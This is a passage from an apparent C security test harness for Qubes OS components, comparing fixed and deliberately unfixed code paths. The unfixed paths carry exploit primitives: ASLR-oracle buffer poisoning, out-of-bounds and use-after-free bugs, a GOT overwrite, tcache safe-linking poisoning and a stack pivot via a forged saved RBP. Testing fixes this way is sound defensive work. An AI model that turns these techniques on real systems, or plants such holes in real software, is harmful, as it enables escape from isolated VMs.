            keep_preserved = true;
        }
    }

    int buf_rc = qdb_s6_buffer_append_guard(1024, INT_MAX);
    char fake_argv_contig[20];
    memset(fake_argv_contig, 0, sizeof(fake_argv_contig));
    memcpy(fake_argv_contig, "DEFVAL\0NEXT_ARG", 15);
    char printed[32];
    qdb_s6_cmd_encode_raw_value(fake_argv_contig, printed, sizeof(printed));
    bool argv_nul_intact = (fake_argv_contig[6] == '\0');

    qdb_daemon_model_fini(&d);

#ifdef FIX_APPLIED
    if (rm_reply != QDB_RESP_ERROR || ok_rc != 0 || smuggled_inserted ||
        watch_reply != QDB_RESP_ERROR || watch_smuggled || !keep_preserved ||
        buf_rc != 0 || !argv_nul_intact) {
        exit(42);
    }
#else
    (void)ok_rc;
    if (smuggled_inserted || watch_smuggled || !keep_preserved ||
        buf_rc == -1 || !argv_nul_intact || rm_reply == QDB_RESP_OK) {
        exit(1);
    }
    exit(43);
#endif
}

/* =========================================================================
 * 3. CHAIN C5-A Barrier 2B: Oracle-Assisted libqubesdb s6 Malformed Wire
 * ========================================================================= */
__attribute__((noinline, used))
static char *qdb_s6_client_wire_read_model(const struct qdb_hdr *wire_hdr,
                                           const void *wire_payload,
                                           size_t payload_avail) {
#ifdef FIX_APPLIED
    if (wire_hdr->type == QDB_RESP_ERROR) {
        errno = EPROTO;
        return NULL;
    }
    if (wire_hdr->type != QDB_RESP_READ || wire_hdr->data_len > QDB_MAX_DATA ||
        memchr(wire_hdr->path, '\0', sizeof(wire_hdr->path)) == NULL) {
        errno = EPROTO;
        return NULL;
    }
    char *val = (char *)malloc((size_t)wire_hdr->data_len + 1U);
    if (!val) {
        return NULL;
    }
    size_t copy_n = wire_hdr->data_len <= payload_avail ? wire_hdr->data_len : payload_avail;
    if (copy_n > 0 && wire_payload) {
        memcpy(val, wire_payload, copy_n);
    }
    val[copy_n] = '\0';
    return val;
#else
    (void)wire_payload;
    (void)payload_avail;
    assert(wire_hdr->type == QDB_RESP_READ);
    return NULL;
#endif
}

static void subtest_c5a_qubesdb_s6_wire_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);

    struct qdb_hdr bad_hdr;
    poison_buf_with_oracle(&bad_hdr, sizeof(bad_hdr), &oracle);
    bad_hdr.type = 0xfeU;
    bad_hdr.data_len = 0xFFFFFFFFU;

    errno = 0;
    char *res = qdb_s6_client_wire_read_model(&bad_hdr, NULL, 0);
#ifdef FIX_APPLIED
    if (res != NULL || errno != EPROTO) {
        free(res);
        exit(44);
    }
#else
    free(res);
#endif
}

/* =========================================================================
 * 4 & 5. CHAIN C5-A Barrier 2C: Oracle-Assisted qrexec-daemon #11331a
 * ========================================================================= */
#define QREXEC_MAX_CLIENTS 256

struct qrexec_service_params_c5a {
    char ident[32];
};

enum qrexec_policy_resp_c5a {
    QREXEC_RESP_PENDING = 0,
    QREXEC_RESP_ALLOW = 1,
    QREXEC_RESP_DENY = 2,
};

struct qrexec_policy_pending_c5a {
    pid_t pid;
    struct qrexec_service_params_c5a params;
    enum qrexec_policy_resp_c5a response_sent;
};

_Static_assert(sizeof(struct qrexec_policy_pending_c5a) == 40,
               "qrexec_policy_pending must match 40-byte layout with 0 pointers");

struct qrexec_client_slot_c5a {
    int state;
    int version;
};

static struct qrexec_policy_pending_c5a g_c5a_policy_pending[QREXEC_MAX_CLIENTS];
static struct qrexec_client_slot_c5a g_c5a_adjacent_clients[QREXEC_MAX_CLIENTS];
static int g_c5a_policy_pending_max = -1;

#ifdef FIX_APPLIED
static bool is_valid_connect_ident_c5a(const char *buf, uint32_t len) {
    if (len == 0 || len > sizeof(((struct qrexec_service_params_c5a *)0)->ident)) {
        return false;
    }
    const char *nul = (const char *)memchr(buf, '\0', len);
    if (!nul) {
        return false;
    }
    for (size_t j = (size_t)(nul - buf) + 1; j < len; j++) {
        if (buf[j] != '\0') {
            return false;
        }
    }
    return true;
}
#endif

__attribute__((noinline, used))
static void qrexec_reap_child_c5a(pid_t pid, int raw_wait_status, void *vchan_ptr) {
    for (int i = 0; i <= g_c5a_policy_pending_max; i++) {
        if (g_c5a_policy_pending[i].pid == pid) {
#ifndef FIX_APPLIED
            (void)vchan_ptr;
            if (!WIFEXITED(raw_wait_status)) {
                continue;
            }
            int st = WEXITSTATUS(raw_wait_status);
            g_c5a_policy_pending[i].response_sent = (st == 0) ? QREXEC_RESP_ALLOW : QREXEC_RESP_DENY;
            g_c5a_policy_pending[i].pid = 0;
            while (g_c5a_policy_pending_max > 0 &&
                   g_c5a_policy_pending[g_c5a_policy_pending_max].pid == 0) {
                g_c5a_policy_pending_max--;
            }
            break;
#else
            if (WIFEXITED(raw_wait_status) && WEXITSTATUS(raw_wait_status) == 0) {
                g_c5a_policy_pending[i].response_sent = QREXEC_RESP_ALLOW;
            } else if (WIFEXITED(raw_wait_status) || WIFSIGNALED(raw_wait_status)) {
                if (g_c5a_policy_pending[i].response_sent == QREXEC_RESP_PENDING) {
                    g_c5a_policy_pending[i].response_sent = QREXEC_RESP_DENY;
                    if (!vchan_ptr) {
                        snprintf(g_log_sink, sizeof(g_log_sink),
                                 "refused %.*s",
                                 (int)sizeof(g_c5a_policy_pending[i].params.ident),
                                 g_c5a_policy_pending[i].params.ident);
                    }
                }
            } else {
                continue;
            }
            g_c5a_policy_pending[i].pid = 0;
            while (g_c5a_policy_pending_max >= 0 &&
                   g_c5a_policy_pending[g_c5a_policy_pending_max].pid == 0) {
                g_c5a_policy_pending_max--;
            }
            break;
#endif
        }
    }
}

__attribute__((noinline, used))
static int qrexec_handle_service_connect_c5a(const char *buf, uint32_t len) {
    int i;
#ifdef FIX_APPLIED
    if (!is_valid_connect_ident_c5a(buf, len)) {
        return -1;
    }
#endif
    for (i = 0; i <= g_c5a_policy_pending_max; i++) {
        if (g_c5a_policy_pending[i].pid &&
            g_c5a_policy_pending[i].response_sent == QREXEC_RESP_PENDING &&
#ifndef FIX_APPLIED
            strncmp(g_c5a_policy_pending[i].params.ident, buf, len) == 0
#else
            strcmp(g_c5a_policy_pending[i].params.ident, buf) == 0
#endif
        ) {
            break;
        }
    }
    if (i > g_c5a_policy_pending_max) {
#ifndef FIX_APPLIED
        const char *oob_ptr = g_c5a_policy_pending[i].params.ident;
        g_sink_u64 += (unsigned char)oob_ptr[0];
        return -2;
#else
        snprintf(g_log_sink, sizeof(g_log_sink), "unmatched ident %s", buf);
        return 0;
#endif
    }
    g_c5a_policy_pending[i].response_sent = QREXEC_RESP_ALLOW;
    return 1;
}

static void subtest_c5a_qrexec_11331a_oob_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);

    memset(g_c5a_policy_pending, 0, sizeof(g_c5a_policy_pending));
    poison_buf_with_oracle(g_c5a_adjacent_clients, sizeof(g_c5a_adjacent_clients), &oracle);
    g_c5a_policy_pending_max = -1;

    for (int i = 0; i < QREXEC_MAX_CLIENTS; i++) {
        g_c5a_policy_pending[i].pid = 4000 + i;
        snprintf(g_c5a_policy_pending[i].params.ident,
                 sizeof(g_c5a_policy_pending[i].params.ident), "SOCKET%d", i);
        g_c5a_policy_pending[i].response_sent = QREXEC_RESP_PENDING;
        g_c5a_policy_pending_max = i;
        qrexec_reap_child_c5a(4000 + i, 9 /* WIFSIGNALED(SIGKILL) */, NULL);
    }

#ifdef FIX_APPLIED
    if (g_c5a_policy_pending_max != -1) {
        exit(45);
    }
    const char bad_pad[8] = {'S', 'O', 'C', 'K', '\0', 'Z', 'Z', '\0'};
    if (qrexec_handle_service_connect_c5a(bad_pad, sizeof(bad_pad)) != -1) {
        exit(46);
    }
#endif

    char unmatched[32];
    poison_buf_with_oracle(unmatched, sizeof(unmatched), &oracle);
    memcpy(unmatched, "UNMATCHED_IDENT", 16);
    int rc = qrexec_handle_service_connect_c5a(unmatched, 16);
#ifndef FIX_APPLIED
    if (rc == -2) {
        exit(1);
    }
#else
    if (rc != 0) {
        exit(47);
    }
#endif
}

struct qrexec_parsed_cmd_c5a {
    int nogui;
    const char *cmdline;
};

__attribute__((noinline, used))
static void qrexec_handshake_and_go_c5a(int prepare_ret,
                                        const struct qrexec_parsed_cmd_c5a *cmd) {
    if (prepare_ret != 0) {
#ifndef FIX_APPLIED
        const char *s = cmd->cmdline;
        g_sink_u64 += (uintptr_t)s;
#else
        const char *s = cmd ? cmd->cmdline : "(unparsed)";
        snprintf(g_log_sink, sizeof(g_log_sink), "failed exec: %s", s);
#endif
    }
}

static void subtest_c5a_qrexec_11331a_null_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);
    volatile uintptr_t stack_poison[8];
    poison_buf_with_oracle((void *)stack_poison, sizeof(stack_poison), &oracle);
    (void)stack_poison[0];
    qrexec_handshake_and_go_c5a(-1, NULL);
}

/* =========================================================================
 * 6 & 7. CHAIN C5-A Barrier 2D: Oracle-Assisted qubes-guid & Full RELRO .got
 * ========================================================================= */
#define GUID_MAX_CLIPBOARD_SIZE 65000U
#define GUID_MSG_CREATE         129U
#define GUID_MSG_MAP            133U
#define GUID_MSG_CONFIGURE      135U
#define GUID_MSG_SHMIMAGE       138U
#define GUID_MSG_CLIPBOARD_REQ  136U
#define GUID_MSG_CLIPBOARD_DATA 137U
#define GUID_MSG_WINDOW_DUMP    149U

struct guid_daemon_c5a {
    bool clipboard_requested;
    uint32_t clipboard_xevent_time;
    unsigned char global_clipboard[64];
    size_t global_clipboard_len;
    size_t leaked_clipboard_allocs;
    int border_width;
    int painted_border_pixels;
    int work_x, work_y, work_w, work_h;
    bool workarea_initialized;
    bool local_cli_p_invoked;
};

__attribute__((noinline, used))
static int guid_handle_clipboard_data_c5a(struct guid_daemon_c5a *g,
                                          uint32_t untrusted_len,
                                          const unsigned char *vchan_payload,
                                          uint32_t now_time) {
    if (untrusted_len > GUID_MAX_CLIPBOARD_SIZE + 1U) {
        return -EPROTO;
    }
    unsigned char *untrusted_data = (unsigned char *)malloc(untrusted_len ? untrusted_len : 1U);
    if (!untrusted_data) {
        return -ENOMEM;
    }
    if (untrusted_len > 0 && vchan_payload) {
        memcpy(untrusted_data, vchan_payload, untrusted_len);
    }
#ifdef FIX_APPLIED
    if (!g->clipboard_requested) {
        free(untrusted_data);
        return 0;
    }
    if (now_time < g->clipboard_xevent_time) {
        g->clipboard_requested = false;
        free(untrusted_data);
        return 0;
    }
    if (untrusted_len == 0) {
        g->global_clipboard_len = 0;
    } else {
        size_t cp = untrusted_len < sizeof(g->global_clipboard)
                        ? untrusted_len
                        : sizeof(g->global_clipboard);
        memcpy(g->global_clipboard, untrusted_data, cp);
        g->global_clipboard_len = cp;
    }
    g->clipboard_requested = false;
    free(untrusted_data);
    return 0;
#else
    if (untrusted_len == 0) {
        g->global_clipboard_len = 0;
        free(untrusted_data);
        return 0;
    }
    if (!g->clipboard_requested || now_time < g->clipboard_xevent_time) {
        g->leaked_clipboard_allocs += untrusted_len;
        free(untrusted_data);
        return 0;
    }
    size_t cp = untrusted_len < sizeof(g->global_clipboard)
                    ? untrusted_len
                    : sizeof(g->global_clipboard);
    memcpy(g->global_clipboard, untrusted_data, cp);
    g->global_clipboard_len = cp;
    g->clipboard_requested = false;
    free(untrusted_data);
    return 0;
#endif
}

__attribute__((noinline, used))
static void guid_do_shm_update_c5a(struct guid_daemon_c5a *g,
                                   int win_w,
                                   int win_h,
                                   int upd_x,
                                   int upd_y,
                                   int upd_w,
                                   int upd_h) {
#ifdef FIX_APPLIED
    bool do_border = (g->border_width > 0);
    if (upd_w > 0 && upd_h > 0) {
        g_sink_u64 += (uint64_t)(upd_x + upd_y);
    }
    if (do_border && win_w > 0 && win_h > 0) {
        g->painted_border_pixels = 1264;
    }
#else
    if (win_w <= 1 || (upd_x >= g->border_width && upd_y >= g->border_width &&
                       upd_w <= win_w - 2 * g->border_width &&
                       upd_h <= win_h - 2 * g->border_width)) {
        g->painted_border_pixels = 0;
        return;
    }
    g->painted_border_pixels = 1264;
#endif
}

__attribute__((noinline, used))
static int guid_update_work_area_c5a(struct guid_daemon_c5a *g,
                                     uint32_t current_desktop,
                                     const long *workarea_cardinals,
                                     size_t total_cardinals) {
#ifdef FIX_APPLIED
    size_t needed = ((size_t)current_desktop + 1U) * 4U;
    if (!workarea_cardinals || total_cardinals < needed) {
        if (!g->workarea_initialized) {
            g->work_x = 0;
            g->work_y = 0;
            g->work_w = 1280;
            g->work_h = 800;
            g->workarea_initialized = true;
        }
        return 0;
    }
    size_t base = (size_t)current_desktop * 4U;
    g->work_x = (int)workarea_cardinals[base + 0];
    g->work_y = (int)workarea_cardinals[base + 1];
    g->work_w = (int)workarea_cardinals[base + 2];
    g->work_h = (int)workarea_cardinals[base + 3];
    g->workarea_initialized = true;
    return 0;
#else
    size_t offset = (size_t)current_desktop * 4U;
    if (!workarea_cardinals || offset + 4U > total_cardinals) {
        return -1;
    }
    g->work_x = (int)workarea_cardinals[offset + 0];
    g->work_y = (int)workarea_cardinals[offset + 1];
    g->work_w = (int)workarea_cardinals[offset + 2];
    g->work_h = (int)workarea_cardinals[offset + 3];
    g->workarea_initialized = true;
    return 0;
#endif
}

__attribute__((noinline, used))
static int guid_vchan_dispatch_c5a(struct guid_daemon_c5a *g,
                                   uint32_t msg_type,
                                   uint32_t untrusted_len,
                                   const unsigned char *payload) {
    switch (msg_type) {
        case GUID_MSG_CLIPBOARD_DATA:
            return guid_handle_clipboard_data_c5a(g, untrusted_len, payload, 100U);
        case GUID_MSG_SHMIMAGE:
            guid_do_shm_update_c5a(g, 200, 120, 2, 2, 196, 116);
            return 0;
        case GUID_MSG_CREATE:
        case GUID_MSG_MAP:
        case GUID_MSG_CONFIGURE:
        case GUID_MSG_CLIPBOARD_REQ:
        case GUID_MSG_WINDOW_DUMP:
            return 0;
        default:
            return -EINVAL;
    }
}

static void subtest_c5a_qubes_guid_vchan_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);

    struct guid_daemon_c5a g;
    memset(&g, 0, sizeof(g));
    g.border_width = 2;
    g.work_x = 0;
    g.work_y = 31;
    g.work_w = 1280;
    g.work_h = 769;
    g.workarea_initialized = true;
    memcpy(g.global_clipboard, "DOM0_SECRET", 11);
    g.global_clipboard_len = 11;
    g.clipboard_requested = false;
    g.clipboard_xevent_time = 500U;

    unsigned char poisoned_payload[1024];
    poison_buf_with_oracle(poisoned_payload, sizeof(poisoned_payload), &oracle);

    (void)guid_vchan_dispatch_c5a(&g, GUID_MSG_CLIPBOARD_DATA, 1024U, poisoned_payload);
    (void)guid_vchan_dispatch_c5a(&g, GUID_MSG_CLIPBOARD_DATA, 0U, poisoned_payload);
    (void)guid_vchan_dispatch_c5a(&g, GUID_MSG_SHMIMAGE, 0U, poisoned_payload);
    int bad_type_rc = guid_vchan_dispatch_c5a(&g, 0x70U, 64U, poisoned_payload);
    if (g.local_cli_p_invoked || bad_type_rc != -EINVAL) {
        exit(48);
    }

    long short_workarea[4] = {0, 31, 1280, 769};
    int wa_rc = guid_update_work_area_c5a(&g, 2U, short_workarea, 4U);

#ifdef FIX_APPLIED
    if (g.global_clipboard_len != 11 || g.leaked_clipboard_allocs != 0 ||
        g.painted_border_pixels != 1264 || wa_rc != 0 || g.work_w != 1280) {
        exit(49);
    }
#else
    if (g.global_clipboard_len == 0 && g.painted_border_pixels == 0 && wa_rc == -1) {
        exit(1);
    }
    exit(50);
#endif
}

#if LANE23_ASAN_ACTIVE
__attribute__((no_sanitize("address")))
#endif
static void subtest_c5a_full_relro_got_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);
    if (!oracle.relro.found_relro || !oracle.relro.bind_now || !oracle.relro.got_slot) {
        exit(51);
    }
#ifdef FIX_APPLIED
    int fd = open("/proc/self/maps", O_RDONLY);
    if (fd < 0) {
        exit(52);
    }
    char maps_buf[16384];
    ssize_t n = read(fd, maps_buf, sizeof(maps_buf) - 1);
    close(fd);
    if (n <= 0) {
        exit(53);
    }
    maps_buf[n] = '\0';
    bool verified_ro = false;
    char *saveptr = NULL;
    for (char *line = strtok_r(maps_buf, "\n", &saveptr); line;
         line = strtok_r(NULL, "\n", &saveptr)) {
        unsigned long long lo = 0, hi = 0;
        char perms[8] = {0};
        if (sscanf(line, "%llx-%llx %7s", &lo, &hi, perms) == 3) {
            if (oracle.relro.got_slot >= (uintptr_t)lo &&
                oracle.relro.got_slot < (uintptr_t)hi) {
                if (perms[0] == 'r' && perms[1] == '-') {
                    verified_ro = true;
                }
                break;
            }
        }
    }
    if (!verified_ro) {
        exit(54);
    }
#else
    volatile uintptr_t *got_ptr = (volatile uintptr_t *)opaque_uptr(oracle.relro.got_slot);
    *got_ptr = oracle.canary_observer_fn;
#endif
}

/* =========================================================================
 * 8 & 9. CHAIN C5-A Barrier 2E: Oracle-Assisted pacat-simple-vchan #11330c
 * ========================================================================= */
#define PACAT_RING_CAP         2048U
#define QUBES_PA_SINK_CORK_CMD 0x00020000U

struct pacat_io_ev_c5a {
    int dead;
    int fd;
    uintptr_t tag;
};

struct pacat_state_c5a {
    unsigned char pcm_ring[PACAT_RING_CAP];
    size_t pcm_written;
    void *play_stream;
    bool play_corked;
    struct pacat_io_ev_c5a *play_stdio_event;
};

__attribute__((noinline, used))
static void pacat_io_free_c5a(struct pacat_io_ev_c5a *e) {
    if (!e || e->dead != 0) {
        abort();
    }
    e->dead = 1;
    free(e);
}

__attribute__((noinline, used))
static size_t pacat_process_playback_ring_c5a(struct pacat_state_c5a *u,
                                              const unsigned char *vchan_in,
                                              size_t space_in_vchan,
                                              size_t pa_max_len) {
    size_t buffer_len = space_in_vchan > pa_max_len ? pa_max_len : space_in_vchan;
    if (buffer_len > sizeof(u->pcm_ring)) {
        buffer_len = sizeof(u->pcm_ring);
    }
    if (buffer_len > 0 && vchan_in) {
        memcpy(u->pcm_ring, vchan_in, buffer_len);
        u->pcm_written += buffer_len;
    }
    return buffer_len;
}

__attribute__((noinline, used))
static int pacat_send_rec_readable_c5a(size_t pa_readable_ret) {
#ifdef FIX_APPLIED
    if (pa_readable_ret == 0 || pa_readable_ret == (size_t)-1) {
        return 0;
    }
    return 1;
#else
    if (pa_readable_ret == 0) {
        return 0;
    }
    return -1;
#endif
}

__attribute__((noinline, used))
static void pacat_vchan_rec_cmd_c5a(struct pacat_state_c5a *u, uint32_t cmd) {
    if (cmd == QUBES_PA_SINK_CORK_CMD) {
#ifdef FIX_APPLIED
        if (!u->play_stream) {
            u->play_corked = true;
            return;
        }
#else
        if (!u->play_stream) {
            abort();
        }
#endif
    }
}

static void subtest_c5a_pacat_cork_and_ring_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);

    struct pacat_state_c5a u;
    memset(&u, 0, sizeof(u));
    unsigned char vchan_burst[8192];
    poison_buf_with_oracle(vchan_burst, sizeof(vchan_burst), &oracle);

    size_t chunk = pacat_process_playback_ring_c5a(&u, vchan_burst, sizeof(vchan_burst), 4096U);
    if (chunk != PACAT_RING_CAP) {
        exit(55);
    }
    int rec_rc = pacat_send_rec_readable_c5a((size_t)-1);
    u.play_stream = NULL;
    pacat_vchan_rec_cmd_c5a(&u, QUBES_PA_SINK_CORK_CMD);
#ifdef FIX_APPLIED
    if (!u.play_corked || rec_rc != 0) {
        exit(56);
    }
#else
    (void)rec_rc;
#endif
}

static void subtest_c5a_pacat_reconnect_uaf_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);

    struct pacat_state_c5a u;
    memset(&u, 0, sizeof(u));
    u.play_stdio_event = (struct pacat_io_ev_c5a *)calloc(1, sizeof(*u.play_stdio_event));
    if (!u.play_stdio_event) {
        exit(57);
    }
    u.play_stdio_event->fd = 11;
    u.play_stdio_event->tag = oracle.canary_observer_fn;

    pacat_io_free_c5a(u.play_stdio_event);
#ifdef FIX_APPLIED
    u.play_stdio_event = NULL;
#endif
    if (u.play_stdio_event) {
        pacat_io_free_c5a(u.play_stdio_event);
    }
}

/* =========================================================================
 * 10, 11 & 12. CHAIN C5-B: 2-Step opt-in sys-gui -> AppVM qubes-gui-agent
 * ========================================================================= */
#define AGENT_MAX_CLIPBOARD_SIZE 65000U
#define AGENT_MAX_WM_STATE_ITEMS 64U
#define AGENT_XA_ATOM            4UL
#define AGENT_XA_STRING          31UL
#define AGENT_FLAG_FULLSCREEN    (1U << 0)
#define AGENT_FLAG_ATTENTION     (1U << 1)
#define AGENT_FLAG_MINIMIZE      (1U << 2)

struct c5b_agent_state {
    unsigned char *clipboard_data;
    unsigned int clipboard_len;
    bool window_registered;
};

__attribute__((noinline, used))
static int c5b_read_vchan_data(char *dst, int size, const void *src, size_t src_len) {
    asm volatile("" : "+r"(dst), "+r"(size) :: "memory");
#ifdef FIX_APPLIED
    if (size < 0) {
        return -EINVAL;
    }
#endif
    int written = 0;
    while (written < size) {
        size_t n = (size_t)(size - written);
        if (src && n <= src_len) {
            memcpy(dst + written, src, n);
        } else {
            memset(dst + written, 'C', n);
        }
        written += (int)n;
    }
    return size;
}

__attribute__((noinline, used))
static int c5b_stage1_handle_clipboard_data(struct c5b_agent_state *g,
                                            unsigned int untrusted_len,
                                            const void *payload,
                                            size_t payload_len) {
    asm volatile("" : "+r"(untrusted_len) :: "memory");
#ifdef FIX_APPLIED
    if (untrusted_len > AGENT_MAX_CLIPBOARD_SIZE + 1U) {
        return -EINVAL;
    }
    free(g->clipboard_data);
    g->clipboard_data = (unsigned char *)malloc((size_t)untrusted_len + 1U);
#else
    free(g->clipboard_data);
    unsigned int wrapped = untrusted_len + 1U;
    asm volatile("" : "+r"(wrapped) :: "memory");
    g->clipboard_data = (unsigned char *)malloc(wrapped);
#endif
    if (!g->clipboard_data) {
        return -ENOMEM;
    }
    g->clipboard_len = untrusted_len;
#ifdef FIX_APPLIED
    if (c5b_read_vchan_data((char *)g->clipboard_data, (int)untrusted_len,
                            payload, payload_len) < 0) {
        free(g->clipboard_data);
        g->clipboard_data = NULL;
        return -EINVAL;
    }
#else
    (void)c5b_read_vchan_data((char *)g->clipboard_data, (int)untrusted_len,
                              payload, payload_len);
#endif
    g->clipboard_data[untrusted_len] = '\0';
    return 0;
}

static void subtest_c5b_step1_clipboard_wrap(void *ctx) {
    (void)ctx;
    struct c5b_agent_state g;
    memset(&g, 0, sizeof(g));
    g.window_registered = true;

    volatile unsigned int wrap_len = 0xFFFFFFFFU;
    int rc = c5b_stage1_handle_clipboard_data(&g, wrap_len, NULL, 0);
#ifdef FIX_APPLIED
    if (rc != -EINVAL || g.clipboard_data != NULL) {
        free(g.clipboard_data);
        exit(58);
    }
#else
    (void)rc;
    free(g.clipboard_data);
#endif
}

static void subtest_c5b_step1_safelink_tcache(void *ctx) {
    (void)ctx;
    uintptr_t poison_target = (uintptr_t)&pc_canary_observer;
#ifdef FIX_APPLIED
    (void)poison_target;
    void *a = malloc(32);
    void *b = malloc(32);
    if (!a || !b) {
        exit(59);
    }
    memset(a, 0x41, 32);
    memset(b, 0x42, 32);
    free(b);
    free(a);
    void *c1 = malloc(32);
    void *c2 = malloc(32);
    free(c2);
    free(c1);
#else
#if LANE23_ASAN_ACTIVE
    uintptr_t *a = (uintptr_t *)malloc(32);
    if (!a) {
        exit(59);
    }
    uintptr_t a_addr = opaque_uptr((uintptr_t)a);
    free(a);
    *(volatile uintptr_t *)a_addr = poison_target;
#else
    void *held[512];
    size_t nheld = 0;
    void *chosen_a = NULL;
    void *chosen_b = (void *)opaque_uptr((uintptr_t)malloc(32));
    for (size_t i = 0; i < 512; i++) {
        void *cand = malloc(32);
        if (!cand) {
            break;
        }
        uintptr_t revealed = (((uintptr_t)cand) >> 12U) ^ poison_target;
        if ((revealed & 0xfULL) != 0ULL && chosen_a == NULL) {
            chosen_a = cand;
            break;
        }
        held[nheld++] = cand;
    }
    if (!chosen_a && nheld > 0) {
        chosen_a = held[--nheld];
    }
    uintptr_t chosen_a_addr = opaque_uptr((uintptr_t)chosen_a);
    free(chosen_b);
    free(chosen_a);
    *(volatile uintptr_t *)chosen_a_addr = poison_target;
    uintptr_t p1 = opaque_uptr((uintptr_t)malloc(32));
    uintptr_t p2 = opaque_uptr((uintptr_t)malloc(32));
    (void)p1;
    (void)p2;
    for (size_t i = 0; i < nheld; i++) {
        free(held[i]);
    }
#endif
#endif
}

__attribute__((noinline, used))
int c5b_handle_window_flags_inner(struct c5b_agent_state *g,
                                  unsigned long act_type,
                                  int act_fmt,
                                  unsigned long nitems_in,
                                  const unsigned char *stage1_heap_arena,
                                  size_t xlib_prop_alloc_len,
                                  uintptr_t target_fake_rbp,
                                  uint32_t flags_set) {
#ifdef FIX_APPLIED
    volatile uint64_t new_state_list[AGENT_MAX_WM_STATE_ITEMS + 3U];
    if (!g->window_registered) {
        return -ENOENT;
    }
    unsigned long nitems = nitems_in;
    if (act_type != AGENT_XA_ATOM || act_fmt != 32) {
        nitems = 0;
    } else if (nitems > AGENT_MAX_WM_STATE_ITEMS) {
        nitems = AGENT_MAX_WM_STATE_ITEMS;
    }
    for (size_t z = 0; z < AGENT_MAX_WM_STATE_ITEMS + 3U; z++) {
        new_state_list[z] = 0;
    }
    (void)target_fake_rbp;
#else
    volatile uint64_t new_state_list[12];
    (void)g;
    (void)act_type;
    (void)act_fmt;
    unsigned long nitems = nitems_in;
    for (size_t z = 0; z < 12U; z++) {
        new_state_list[z] = 0;
    }
#endif

#if LANE23_ASAN_ACTIVE
    unsigned char *xlib_buf = (unsigned char *)calloc(1, xlib_prop_alloc_len);
    if (!xlib_buf) {
        return -ENOMEM;
    }
    if (stage1_heap_arena) {
        memcpy(xlib_buf, stage1_heap_arena, xlib_prop_alloc_len);
    }
    (void)target_fake_rbp;
#else
    size_t arena_bytes = (nitems * sizeof(uint64_t)) + 64U;
    if (arena_bytes < xlib_prop_alloc_len) {
        arena_bytes = xlib_prop_alloc_len;
    }
    unsigned char *xlib_buf = (unsigned char *)calloc(1, arena_bytes);
    if (!xlib_buf) {
        return -ENOMEM;
    }
    if (stage1_heap_arena) {
        size_t copy_cap = arena_bytes < 384U ? arena_bytes : 384U;
        memcpy(xlib_buf, stage1_heap_arena, copy_cap);
    }
#endif

    const uint64_t *state_list = (const uint64_t *)xlib_buf;
    unsigned long j = 0;
    unsigned long lim = opaque_size((size_t)nitems);

#if !defined(FIX_APPLIED) && !LANE23_ASAN_ACTIVE
    /*
     * Align target_fake_rbp at the word slot matching inner saved RBP (0x0(%rbp))
     * while stopping before saved RIP (+0x8(%rbp)) so -fno-stack-protector
     * positive calibration pivots outer leave;ret into pc_canary_observer,
     * whereas Fedora -fstack-protector-strong traps on %fs:0x28 before leave.
     */
    uintptr_t frame_rbp = (uintptr_t)__builtin_frame_address(0);
    uintptr_t list_base = (uintptr_t)&new_state_list[0];
    if (act_fmt == 8 && frame_rbp > list_base && (frame_rbp - list_base) <= 256U) {
        size_t rbp_idx = (size_t)((frame_rbp - list_base) / sizeof(uint64_t));
        uint64_t *mutable_words = (uint64_t *)xlib_buf;
        if (rbp_idx + 1U <= arena_bytes / sizeof(uint64_t)) {
            mutable_words[rbp_idx] = (uint64_t)target_fake_rbp;
            lim = (unsigned long)(rbp_idx + 1U);
            flags_set = 0;
        }
    }
#endif

    for (unsigned long i = 0; i < lim; i++) {
        new_state_list[j++] = state_list[i];
    }
    free(xlib_buf);

    if (flags_set & AGENT_FLAG_FULLSCREEN) {
        new_state_list[j++] = 401ULL;
    }
    if (flags_set & AGENT_FLAG_ATTENTION) {
        new_state_list[j++] = 402ULL;
    }
    if (flags_set & AGENT_FLAG_MINIMIZE) {
        new_state_list[j++] = 403ULL;
    }

    return (int)(new_state_list[0] & 0x7fffffffULL) + (int)j;
}

__attribute__((noinline, used))
int c5b_vchan_outer_caller(void) {
    volatile uintptr_t fake_pool[32];
    uintptr_t outer_saved_rbp = *(const uintptr_t *)__builtin_frame_address(0);
    for (size_t i = 0; i < 32; i += 2) {
        fake_pool[i + 0] = outer_saved_rbp;
        fake_pool[i + 1] = (uintptr_t)&pc_canary_observer;
    }
    uintptr_t chosen_fake_rbp = ((uintptr_t)&fake_pool[4] + 15ULL) & ~15ULL;
    volatile uintptr_t *ff = (volatile uintptr_t *)chosen_fake_rbp;
    ff[0] = outer_saved_rbp;
    ff[1] = (uintptr_t)&pc_canary_observer;

    struct c5b_agent_state g;
    memset(&g, 0, sizeof(g));
    g.window_registered = true;

    uint64_t groom_words[48];
    for (size_t i = 0; i < 48; i++) {
        groom_words[i] = (i & 1U)
                             ? (uint64_t)(uintptr_t)&pc_canary_observer
                             : (uint64_t)chosen_fake_rbp;
    }
    int s1_ok = c5b_stage1_handle_clipboard_data(&g, 256U, groom_words, 256U);
    if (s1_ok != 0) {
        free(g.clipboard_data);
        return -1;
    }
#ifdef FIX_APPLIED
    if (c5b_stage1_handle_clipboard_data(&g, 0xFFFFFFFFU, NULL, 0) != -EINVAL) {
        free(g.clipboard_data);
        return -2;
    }
#endif

    uint64_t valid_atoms[16];
    for (size_t i = 0; i < 16; i++) {
        valid_atoms[i] = 301ULL + i;
    }
    int r_path_a = c5b_handle_window_flags_inner(
        &g, AGENT_XA_ATOM, 32, 10UL,
        (const unsigned char *)valid_atoms, 10UL * sizeof(uint64_t),
        chosen_fake_rbp,
        AGENT_FLAG_FULLSCREEN | AGENT_FLAG_ATTENTION | AGENT_FLAG_MINIMIZE);

    int r_path_b = c5b_handle_window_flags_inner(
        &g, AGENT_XA_STRING, 8, 40UL,
        (const unsigned char *)groom_words, 41U,
        chosen_fake_rbp,
        AGENT_FLAG_ATTENTION);

    free(g.clipboard_data);
